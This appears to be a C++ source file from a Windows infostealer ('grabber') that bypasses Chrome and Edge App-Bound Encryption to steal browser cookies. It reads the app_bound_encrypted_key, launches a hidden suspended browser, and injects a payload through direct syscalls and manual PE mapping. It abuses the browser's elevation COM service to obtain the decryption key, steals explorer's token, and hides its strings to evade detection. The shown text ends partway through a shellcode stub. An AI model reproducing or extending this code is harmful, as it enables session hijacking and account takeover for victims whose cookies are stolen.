// language: C++, file: abe_v20.cpp, target: Windows x64, MSVC/GCC
// ABE v20 completo dentro do agente: le o app_bound_encrypted_key do Local
// State, sobe um chrome.exe com perfil descartavel, injeta o payload COM por
// syscall direto, pega a chave de 32 bytes com o IElevator2 e decifra os
// cookies v20 de cada perfil (AES-256-GCM), inclusive com o navegador aberto
// (handle duplicado do network service, sem matar o chrome).
#include "abe_v20.h"

#include <windows.h>
#include <bcrypt.h>
#include <psapi.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <objbase.h>
#include <oleauto.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#include "abe_v20_blob.h"
#include "stack_spoof_api.h"

namespace {

constexpr ULONG kSystemExtendedHandleInformation = 64;
constexpr ULONG kProcessCommandLineInformation = 60;
constexpr NTSTATUS kInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);

const CLSID kClsidElevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
const IID kIidElevator2 =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};
const CLSID kClsidEdge =
    {0x1FCBE96C, 0x1697, 0x43AF, {0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}};
const IID kIidEdge2 =
    {0x8F7B6792, 0x784D, 0x4047, {0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}};
struct Navegador {
    std::wstring exe;
    std::wstring user_data;
    bool edge = false;
};

struct HandleEntryEx {
    void* Object;
    ULONG_PTR UniqueProcessId;
    HANDLE HandleValue;
    ULONG GrantedAccess;
    USHORT CreatorBackTraceIndex;
    USHORT ObjectTypeIndex;
    ULONG HandleAttributes;
    ULONG Reserved;
};
struct HandleInfoEx {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    HandleEntryEx Handles[1];
};

using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(ULONG, void*, ULONG, ULONG*);
using NtDuplicateObjectFn = NTSTATUS(NTAPI*)(HANDLE, HANDLE, HANDLE, PHANDLE,
                                             ACCESS_MASK, ULONG, ULONG);
using NtQueryObjectFn = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG, ULONG*);
using NtQueryInformationProcessFn = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG,
                                                     ULONG*);

struct Ntdll {
    NtQuerySystemInformationFn query = nullptr;
    NtDuplicateObjectFn duplicate = nullptr;
    NtQueryObjectFn query_object = nullptr;
    NtQueryInformationProcessFn query_process = nullptr;
};

struct SnapshotHandles {
    std::vector<unsigned char> buffer;
    const HandleInfoEx* info = nullptr;
    bool ok = false;
};

// ---------------------------------------------------------------- utilitarios

bool enable_privilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                          &token))
        return false;
    LUID luid{};
    TOKEN_PRIVILEGES tp{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) != 0;
    }
    CloseHandle(token);
    return ok;
}

bool is_elevated() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
    TOKEN_ELEVATION elev{};
    DWORD size = sizeof(elev);
    bool elevado = false;
    if (GetTokenInformation(token, TokenElevation, &elev, sizeof(elev), &size))
        elevado = elev.TokenIsElevated != 0;
    CloseHandle(token);
    return elevado;
}

std::wstring chrome_exe() {
    wchar_t pf[MAX_PATH] = {};
    DWORD n = GetEnvironmentVariableW(L"PROGRAMFILES", pf, MAX_PATH);
    if (n > 0) {
        std::wstring p(pf, n);
        p += L"\\Google\\Chrome\\Application\\chrome.exe";
        if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) return p;
    }
    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                      L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
                      0, KEY_READ, &key) == ERROR_SUCCESS) {
        wchar_t value[MAX_PATH] = {};
        DWORD size = sizeof(value);
        DWORD type = 0;
        const LONG r = RegQueryValueExW(key, nullptr, nullptr, &type,
                                        reinterpret_cast<LPBYTE>(value), &size);
        RegCloseKey(key);
        if (r == ERROR_SUCCESS && type == REG_SZ) return value;
    }
    return {};
}

bool arquivo_existe(const std::wstring& p) {
    return GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES;
}

std::wstring edge_exe() {
    wchar_t pf86[MAX_PATH] = {};
    DWORD n = GetEnvironmentVariableW(L"ProgramFiles(x86)", pf86, MAX_PATH);
    if (n > 0) {
        std::wstring p(pf86, n);
        p += L"\\Microsoft\\Edge\\Application\\msedge.exe";
        if (arquivo_existe(p)) return p;
    }
    wchar_t pf[MAX_PATH] = {};
    n = GetEnvironmentVariableW(L"PROGRAMFILES", pf, MAX_PATH);
    if (n > 0) {
        std::wstring p(pf, n);
        p += L"\\Microsoft\\Edge\\Application\\msedge.exe";
        if (arquivo_existe(p)) return p;
    }
    return {};
}

// Escolhe o navegador pela existencia do perfil (Local State), nao so do exe.
Navegador detectar_navegador() {
    wchar_t local[MAX_PATH] = {};
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH) == 0) return {};
    const std::wstring base(local);
    const std::wstring chrome = chrome_exe();
    const std::wstring chrome_ud = base + XOBFW(L"\\Google\\Chrome\\User Data");
    const bool chrome_ok = !chrome.empty() && arquivo_existe(chrome_ud + XOBFW(L"\\Local State"));
    const std::wstring edge = edge_exe();
    const std::wstring edge_ud = base + XOBFW(L"\\Microsoft\\Edge\\User Data");
    const bool edge_ok = !edge.empty() && arquivo_existe(edge_ud + XOBFW(L"\\Local State"));

    // Override do operador/teste: GRABBER_ABE_BROWSER=chrome|edge
    wchar_t pref[16] = {};
    if (GetEnvironmentVariableW(L"GRABBER_ABE_BROWSER", pref, 16) > 0) {
        if (_wcsicmp(pref, L"edge") == 0 && edge_ok) return {edge, edge_ud, true};
        if (_wcsicmp(pref, L"chrome") == 0 && chrome_ok) return {chrome, chrome_ud, false};
    }
    if (chrome_ok) return {chrome, chrome_ud, false};
    if (edge_ok) return {edge, edge_ud, true};
    return {};
}
std::string read_file_text(const std::wstring& path) {
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return {};
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(f, &size) || size.QuadPart <= 0 || size.QuadPart > 8 * 1024 * 1024) {
        CloseHandle(f);
        return {};
    }
    std::string data(static_cast<size_t>(size.QuadPart), 0);
    DWORD read = 0;
    const bool ok = ReadFile(f, data.data(), static_cast<DWORD>(data.size()), &read,
                             nullptr) != 0;
    CloseHandle(f);
    if (!ok) return {};
    data.resize(read);
    return data;
}

std::vector<unsigned char> b64_decode(const std::string& text) {
    static const signed char map[256] = {
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,
        52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-2,-1,-1,
        -1,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,
        15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
        -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,
        41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    };
    std::vector<unsigned char> out;
    uint32_t acc = 0;
    int bits = 0;
    for (unsigned char c : text) {
        const signed char v = map[c];
        if (v == -1) continue;
        if (v == -2) break;
        acc = (acc << 6) | static_cast<uint32_t>(v);
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out.push_back(static_cast<unsigned char>((acc >> bits) & 0xFF));
        }
    }
    return out;
}

std::string hex_encode(const std::vector<unsigned char>& data) {
    static const char* hx = "0123456789abcdef";
    std::string out;
    out.reserve(data.size() * 2);
    for (unsigned char b : data) {
        out.push_back(hx[b >> 4]);
        out.push_back(hx[b & 0x0F]);
    }
    return out;
}

std::string hex_encode(const unsigned char* data, size_t n) {
    static const char* hx = "0123456789abcdef";
    std::string out;
    out.reserve(n * 2);
    for (size_t i = 0; i < n; ++i) {
        out.push_back(hx[data[i] >> 4]);
        out.push_back(hx[data[i] & 0x0F]);
    }
    return out;
}

bool extract_blob(const std::string& json, std::vector<unsigned char>& blob) {
    const std::string tag = XOBF("\"app_bound_encrypted_key\":\"");
    size_t pos = json.find(tag);
    if (pos == std::string::npos) return false;
    pos += tag.size();
    size_t end = json.find('"', pos);
    if (end == std::string::npos || end <= pos) return false;
    blob = b64_decode(json.substr(pos, end - pos));
    return blob.size() > 4;
}

std::string json_escape(const std::string& s) {
    std::string out;
    for (char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (static_cast<unsigned char>(c) < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", c);
                    out += buf;
                } else {
                    out += c;
                }
        }
    }
    return out;
}

std::string narrow(const wchar_t* text) {
    if (!text) return {};
    const int n = WideCharToMultiByte(CP_UTF8, 0, text, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 1) return {};
    std::string out(static_cast<size_t>(n - 1), 0);
    WideCharToMultiByte(CP_UTF8, 0, text, -1, out.data(), n, nullptr, nullptr);
    return out;
}

// ---------------------------------------------------------------- syscalls

void* direct_stub(const char* name) {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (!nt) return nullptr;
    const BYTE* fn = reinterpret_cast<const BYTE*>(GetProcAddress(nt, name));
    if (!fn) return nullptr;
    DWORD ssn = 0;
    bool achou = false;
    for (int i = 0; i < 16 && !achou; ++i) {
        if (fn[i] == 0x4C && fn[i + 1] == 0x8B && fn[i + 2] == 0xD1 &&
            fn[i + 3] == 0xB8) {
            memcpy(&ssn, fn + i + 4, sizeof(ssn));
            achou = true;
        }
    }
    if (!achou) return nullptr;
    BYTE stub[64] = {0x4C, 0x8B, 0xD1, 0xB8, 0, 0, 0, 0, 0x0F, 0x05, 0xC3};
    memcpy(stub + 4, &ssn, sizeof(ssn));
    void* mem = VirtualAlloc(nullptr, sizeof(stub), MEM_COMMIT | MEM_RESERVE,
                             PAGE_EXECUTE_READWRITE);
    if (!mem) return nullptr;
    memcpy(mem, stub, sizeof(stub));
    return mem;
}

Ntdll load_ntdll() {
    Ntdll api{};
    HMODULE module = GetModuleHandleW(L"ntdll.dll");
    if (!module) return api;
    api.query = reinterpret_cast<NtQuerySystemInformationFn>(
        GetProcAddress(module, "NtQuerySystemInformation"));
    api.duplicate = reinterpret_cast<NtDuplicateObjectFn>(
        GetProcAddress(module, "NtDuplicateObject"));
    api.query_object = reinterpret_cast<NtQueryObjectFn>(
        GetProcAddress(module, "NtQueryObject"));
    api.query_process = reinterpret_cast<NtQueryInformationProcessFn>(
        GetProcAddress(module, "NtQueryInformationProcess"));
    return api;
}

// ---------------------------------------------------------------- processo

bool launch_chrome(const std::wstring& exe, const std::wstring& cmd,
                   PROCESS_INFORMATION* pi, std::string* erro) {
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    std::vector<wchar_t> cmdline(cmd.begin(), cmd.end());
    cmdline.push_back(0);
    if (!is_elevated()) {
        if (!CreateProcessW(exe.c_str(), cmdline.data(), nullptr, nullptr, FALSE,
                            CREATE_SUSPENDED | CREATE_NO_WINDOW, nullptr, nullptr, &si,
                            pi)) {
            *erro = "CreateProcess " + std::to_string(GetLastError());
            return false;
        }
        return true;
    }
    // Sessao elevada: chrome elevado se re-executa e sai. Roda com o token do
    // shell para ter um browser de integridade media, estavel para injecao.
    DWORD explorer = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W entry{};
        entry.dwSize = sizeof(entry);
        if (Process32FirstW(snap, &entry)) {
            do {
                if (_wcsicmp(entry.szExeFile, L"explorer.exe") == 0) {
                    explorer = entry.th32ProcessID;
                    break;
                }
            } while (Process32NextW(snap, &entry));
        }
        CloseHandle(snap);
    }
    if (!explorer) {
        *erro = "explorer ausente";
        return false;
    }
    HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, explorer);
    HANDLE token = nullptr;
    if (!proc || !OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY,
                                   &token)) {
        *erro = XOBF("token do explorer ")+ std::to_string(GetLastError());
        if (proc) CloseHandle(proc);
        return false;
    }
    CloseHandle(proc);
    enable_privilege(L"SeIncreaseQuotaPrivilege");
    enable_privilege(XOBFW(L"SeAssignPrimaryTokenPrivilege"));
    enable_privilege(L"SeImpersonatePrivilege");
    HANDLE primary = nullptr;
    if (!DuplicateTokenEx(token, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                          TokenPrimary, &primary)) {
        *erro = XOBF("DuplicateTokenEx ")+ std::to_string(GetLastError());
        CloseHandle(token);
        return false;
    }
    CloseHandle(token);
    const BOOL ok = CreateProcessWithTokenW(primary, LOGON_WITH_PROFILE, exe.c_str(),
                                            cmdline.data(),
                                            CREATE_SUSPENDED | CREATE_NO_WINDOW, nullptr,
                                            nullptr, &si, pi);
    CloseHandle(primary);
    if (!ok) {
        *erro = XOBF("CreateProcessWithTokenW ")+ std::to_string(GetLastError());
        return false;
    }
    return true;
}

bool inject_dll(DWORD pid, const std::wstring& dll_path, std::string* erro,
                bool* via_syscall) {
    *via_syscall = false;
    HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!proc) {
        *erro = "OpenProcess " + std::to_string(GetLastError());
        return false;
    }
    using NtAllocateFn = NTSTATUS(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG,
                                          ULONG);
    using NtWriteFn = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
    using NtProtectFn = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
    using NtCreateThreadExFn = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, PVOID, HANDLE,
                                                 PVOID, PVOID, ULONG, SIZE_T, SIZE_T,
                                                 SIZE_T, PVOID);
    const SIZE_T bytes = (dll_path.size() + 1) * sizeof(wchar_t);
    void* mem = nullptr;
    SIZE_T regiao = bytes;
    auto nt_alloc = reinterpret_cast<NtAllocateFn>(direct_stub("NtAllocateVirtualMemory"));
    auto nt_write = reinterpret_cast<NtWriteFn>(direct_stub("NtWriteVirtualMemory"));
    auto nt_protect = reinterpret_cast<NtProtectFn>(direct_stub("NtProtectVirtualMemory"));
    auto nt_thread = reinterpret_cast<NtCreateThreadExFn>(direct_stub("NtCreateThreadEx"));
    if (nt_alloc && nt_write) {
        if (nt_alloc(proc, &mem, 0, &regiao, MEM_COMMIT | MEM_RESERVE,
                     PAGE_READWRITE) == 0 &&
            mem) {
            SIZE_T escrito = 0;
            if (nt_write(proc, mem, const_cast<wchar_t*>(dll_path.c_str()), bytes,
                         &escrito) == 0 &&
                escrito == bytes) {
                *via_syscall = true;
            }
        }
    }
    if (!*via_syscall) {
        mem = VirtualAllocEx(proc, nullptr, bytes, MEM_COMMIT | MEM_RESERVE,
                             PAGE_READWRITE);
        if (!mem || !WriteProcessMemory(proc, mem, dll_path.c_str(), bytes, nullptr)) {
            *erro = "alocacao remota " + std::to_string(GetLastError());
            CloseHandle(proc);
            return false;
        }
    }

    HMODULE local_kernel = GetModuleHandleW(L"kernel32.dll");
    FARPROC load_library = GetProcAddress(local_kernel, "LoadLibraryW");
    const DWORD_PTR rva = reinterpret_cast<DWORD_PTR>(load_library) -
                          reinterpret_cast<DWORD_PTR>(local_kernel);
    DWORD_PTR remote_base = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap != INVALID_HANDLE_VALUE) {
        MODULEENTRY32W mod{};
        mod.dwSize = sizeof(mod);
        if (Module32FirstW(snap, &mod)) {
            do {
                if (_wcsicmp(mod.szModule, L"kernel32.dll") == 0) {
                    remote_base = reinterpret_cast<DWORD_PTR>(mod.modBaseAddr);
                    break;
                }
            } while (Module32NextW(snap, &mod));
        }
        CloseHandle(snap);
    }
    if (!remote_base) {
        HMODULE mods[1024] = {};
        DWORD needed = 0;
        if (EnumProcessModulesEx(proc, mods, sizeof(mods), &needed, LIST_MODULES_64BIT)) {
            const DWORD count = needed / sizeof(HMODULE);
            for (DWORD i = 0; i < count && i < 1024; ++i) {
                wchar_t name[MAX_PATH] = {};
                if (GetModuleBaseNameW(proc, mods[i], name, MAX_PATH) &&
                    _wcsicmp(name, L"kernel32.dll") == 0) {
                    remote_base = reinterpret_cast<DWORD_PTR>(mods[i]);
                    break;
                }
            }
        }
    }
    if (!remote_base) {
        *erro = "kernel32 remoto nao achado";
        CloseHandle(proc);
        return false;
    }

    HANDLE thread = nullptr;
    NTSTATUS st = static_cast<NTSTATUS>(0xC0000001L);
    if (nt_thread) {
        st = nt_thread(&thread, THREAD_ALL_ACCESS, nullptr, proc,
                       reinterpret_cast<PVOID>(remote_base + rva), mem, 0, 0, 0, 0,
                       nullptr);
    }
    if (st < 0 || !thread) {
        thread = CreateRemoteThread(proc, nullptr, 0,
                                    reinterpret_cast<LPTHREAD_START_ROUTINE>(
                                        remote_base + rva),
                                    mem, 0, nullptr);
        *via_syscall = false;
        if (!thread) {
            *erro = "CreateRemoteThread " + std::to_string(GetLastError());
            CloseHandle(proc);
            return false;
        }
    }
    WaitForSingleObject(thread, 12000);
    CloseHandle(thread);
    if (nt_protect) {
        void* base = mem;
        SIZE_T tam = bytes;
        ULONG velho = 0;
        nt_protect(proc, &base, &tam, PAGE_READONLY, &velho);
    }
    CloseHandle(proc);
    return true;
}

// Mapeamento em memoria do payload no processo alvo: sem DLL em disco.
// Copia a imagem, aplica relocacoes e imports (modulos remotos), escreve e
// chama a entry (DllMain) por um stub de thread.
uintptr_t modulo_remoto(DWORD pid, const wchar_t* nome) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    MODULEENTRY32W mod{};
    mod.dwSize = sizeof(mod);
    uintptr_t base = 0;
    if (Module32FirstW(snap, &mod)) {
        do {
            if (_wcsicmp(mod.szModule, nome) == 0) {
                base = reinterpret_cast<uintptr_t>(mod.modBaseAddr);
                break;
            }
        } while (Module32NextW(snap, &mod));
    }
    CloseHandle(snap);
    return base;
}

bool carregar_dll_remota(HANDLE proc, DWORD pid, const wchar_t* caminho,
                         uintptr_t* base_out, std::string* erro) {
    const size_t bytes = (wcslen(caminho) + 1) * sizeof(wchar_t);
    void* mem = VirtualAllocEx(proc, nullptr, bytes, MEM_COMMIT | MEM_RESERVE,
                               PAGE_READWRITE);
    if (!mem) {
        *erro = "alloc path remoto";
        return false;
    }
    if (!WriteProcessMemory(proc, mem, caminho, bytes, nullptr)) {
        *erro = "write path remoto";
        return false;
    }
    const uintptr_t k32 = modulo_remoto(pid, L"kernel32.dll");
    HMODULE local_k32 = GetModuleHandleW(L"kernel32.dll");
    if (!k32 || !local_k32) {
        *erro = "kernel32 remoto";
        return false;
    }
    const FARPROC load = GetProcAddress(local_k32, "LoadLibraryW");
    if (!load) {
        *erro = "LoadLibraryW";
        return false;
    }
    const uintptr_t alvo = k32 + (reinterpret_cast<uintptr_t>(load) -
                                  reinterpret_cast<uintptr_t>(local_k32));
    HANDLE th = CreateRemoteThread(proc, nullptr, 0,
                                   reinterpret_cast<LPTHREAD_START_ROUTINE>(alvo),
                                   mem, 0, nullptr);
    if (!th) {
        *erro = "thread LoadLibraryW";
        return false;
    }
    WaitForSingleObject(th, 10000);
    CloseHandle(th);
    const wchar_t* barra = wcsrchr(caminho, L'\\');
    *base_out = modulo_remoto(pid, barra ? barra + 1 : caminho);
    if (!*base_out) *erro = "modulo remoto nao achado";
    return *base_out != 0;
}

bool injetar_imagem(DWORD pid, const unsigned char* blob, size_t blob_n,
                    std::string* erro) {
    if (blob_n < sizeof(IMAGE_DOS_HEADER)) {
        *erro = "blob curto";
        return false;
    }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(blob);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        *erro = "sem MZ";
        return false;
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(
        blob + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        *erro = "PE invalido";
        return false;
    }
    const size_t image_size = nt->OptionalHeader.SizeOfImage;
    if (image_size == 0 || image_size > 64u * 1024u * 1024u) {
        *erro = "SizeOfImage";
        return false;
    }
    std::vector<unsigned char> img(image_size, 0);
    const size_t headers = nt->OptionalHeader.SizeOfHeaders;
    memcpy(img.data(), blob, headers < blob_n ? headers : blob_n);
    const auto* sec = IMAGE_FIRST_SECTION(nt);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        if (!sec[i].SizeOfRawData) continue;
        const size_t dst = sec[i].VirtualAddress;
        const size_t src = sec[i].PointerToRawData;
        size_t tam = sec[i].SizeOfRawData;
        if (dst >= image_size) continue;
        if (dst + tam > image_size) tam = image_size - dst;
        if (src + tam > blob_n) tam = blob_n > src ? blob_n - src : 0;
        if (tam) memcpy(img.data() + dst, blob + src, tam);
    }

    HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!proc) {
        *erro = "OpenProcess " + std::to_string(GetLastError());
        return false;
    }
    void* remote = VirtualAllocEx(proc,
                                  reinterpret_cast<void*>(nt->OptionalHeader.ImageBase),
                                  image_size, MEM_COMMIT | MEM_RESERVE,
                                  PAGE_EXECUTE_READWRITE);
    if (!remote) {
        remote = VirtualAllocEx(proc, nullptr, image_size, MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    }
    if (!remote) {
        *erro = "VirtualAllocEx imagem";
        CloseHandle(proc);
        return false;
    }
    const int64_t delta = reinterpret_cast<int64_t>(remote) -
                          static_cast<int64_t>(nt->OptionalHeader.ImageBase);

    // relocacoes
    if (delta) {
        const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (dir.VirtualAddress && dir.Size) {
            auto* bloco = reinterpret_cast<IMAGE_BASE_RELOCATION*>(img.data() +
                                                                   dir.VirtualAddress);
            auto* fim = reinterpret_cast<unsigned char*>(bloco) + dir.Size;
            while (reinterpret_cast<unsigned char*>(bloco) + sizeof(*bloco) <= fim &&
                   bloco->SizeOfBlock >= sizeof(*bloco)) {
                const DWORD qtd = (bloco->SizeOfBlock - sizeof(*bloco)) / sizeof(WORD);
                auto* entradas = reinterpret_cast<WORD*>(bloco + 1);
                for (DWORD i = 0; i < qtd; ++i) {
                    const WORD tipo = entradas[i] >> 12;
                    const WORD off = entradas[i] & 0x0FFF;
                    if (tipo == IMAGE_REL_BASED_DIR64) {
                        auto* local = reinterpret_cast<uint64_t*>(
                            img.data() + bloco->VirtualAddress + off);
                        *local = static_cast<uint64_t>(*local + delta);
                    }
                }
                bloco = reinterpret_cast<IMAGE_BASE_RELOCATION*>(
                    reinterpret_cast<unsigned char*>(bloco) + bloco->SizeOfBlock);
            }
        }
    }

    // imports
    const auto& imp = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (imp.VirtualAddress) {
        auto* desc = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(img.data() +
                                                                imp.VirtualAddress);
        for (; desc->Name; ++desc) {
            const char* nome_dll = reinterpret_cast<const char*>(img.data() + desc->Name);
            HMODULE local = LoadLibraryA(nome_dll);
            if (!local) {
                *erro = std::string("LoadLibrary local ") + nome_dll;
                CloseHandle(proc);
                return false;
            }
            // O nome real do modulo pode diferir do nome importado (apiset -> ucrtbase).
            char real_path[MAX_PATH] = {};
            GetModuleFileNameA(local, real_path, MAX_PATH);
            const char* real_nome = strrchr(real_path, '\\');
            real_nome = real_nome ? real_nome + 1 : real_path;
            wchar_t nome_w[MAX_PATH] = {};
            MultiByteToWideChar(CP_ACP, 0, real_nome, -1, nome_w, MAX_PATH);
            uintptr_t remoto = modulo_remoto(pid, nome_w);
            if (!remoto) {
                std::wstring caminho;
                wchar_t sys32[MAX_PATH] = {};
                GetSystemDirectoryW(sys32, MAX_PATH);
                caminho = std::wstring(sys32) + L"\\" + nome_w;
                if (!carregar_dll_remota(proc, pid, caminho.c_str(), &remoto, erro)) {
                    CloseHandle(proc);
                    return false;
                }
            }
            const uintptr_t base_local = reinterpret_cast<uintptr_t>(local);
            auto* orig = reinterpret_cast<IMAGE_THUNK_DATA64*>(
                img.data() + (desc->OriginalFirstThunk ? desc->OriginalFirstThunk
                                                       : desc->FirstThunk));
            auto* iat = reinterpret_cast<IMAGE_THUNK_DATA64*>(img.data() +
                                                              desc->FirstThunk);
            for (; orig->u1.AddressOfData; ++orig, ++iat) {
                FARPROC fn = nullptr;
                if (orig->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    fn = GetProcAddress(local, reinterpret_cast<LPCSTR>(
                                                   orig->u1.Ordinal & 0xFFFF));
                } else {
                    const char* nome_fn = reinterpret_cast<const char*>(
                        img.data() + orig->u1.AddressOfData + 2);
                    fn = GetProcAddress(local, nome_fn);
                }
                if (!fn) {
                    *erro = std::string("import ") + nome_dll;
                    CloseHandle(proc);
                    return false;
                }
                iat->u1.Function = remoto +
                                   (reinterpret_cast<uintptr_t>(fn) - base_local);
            }
        }
    }

    SIZE_T escrito = 0;
    if (!WriteProcessMemory(proc, remote, img.data(), image_size, &escrito) ||
        escrito != image_size) {
        *erro = "WriteProcessMemory imagem";
        VirtualFreeEx(proc, remote, 0, MEM_RELEASE);
        CloseHandle(proc);
        return false;
    }

    // callbacks de TLS (CRT do MinGW) antes do DllMain
    uint64_t callbacks[16] = {};
    int n_callbacks = 0;
    const auto& tlsdir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (tlsdir.VirtualAddress) {
        auto* tls = reinterpret_cast<IMAGE_TLS_DIRECTORY64*>(
            img.data() + tlsdir.VirtualAddress);
        const uint64_t cb = tls->AddressOfCallBacks;
        const uintptr_t off = cb - reinterpret_cast<uintptr_t>(remote);
        if (cb && off < image_size) {
            auto* arr = reinterpret_cast<uint64_t*>(img.data() + off);
            for (int i = 0; i < 16 && arr[i]; ++i) callbacks[n_callbacks++] = arr[i];
        }
    }

    // stub: callbacks(base, DLL_PROCESS_ATTACH, 0) e DllMain(base, ...)
    const uintptr_t entry = reinterpret_cast<uintptr_t>(remote) +
                            nt->OptionalHeader.AddressOfEntryPoint;
    unsigned char stub[64] = {};
    size_t pos = 0;
    auto emit = [&](const void* dados, size_t n) {
        memcpy(stub + pos, dados, n);
        pos += n;
    };
    const uint64_t base_remote = reinterpret_cast<uint64_t>(remote);
    for (int i = 0; i < n_callbacks; ++i) {
        const BYTE mov_rcx[] = {0x48, 0xB9};
        emit(mov_rcx, sizeof(mov_rcx));
        emit(&base_remote, 8);
        const BYTE mov_edx[] = {0xBA, 0x01, 0x00, 0x00, 0x00};
        emit(mov_edx, sizeof(mov_edx));
        const BYTE xor_r8[] = {0x45, 0x33, 0xC0};
        emit(xor_r8, sizeof(xor_r8));
        const BYTE mov_rax[] = {0x48, 0xB8};
        emit(mov_rax, sizeof(mov_rax));
        emit(&callbacks[i], 8);
        const BYTE call_cb[] = {0xFF, 0xD0};
        emit(call_cb, sizeof(call_cb));
    }
    const BYTE mov_rcx2[] = {0x48, 0xB9};
    emit(mov_rcx2, sizeof(mov_rcx2));
    emit(&base_remote, 8);
    const BYTE mov_edx2[] = {0xBA, 0x01, 0x00, 0x00, 0x00};
    emit(mov_edx2, sizeof(mov_edx2));
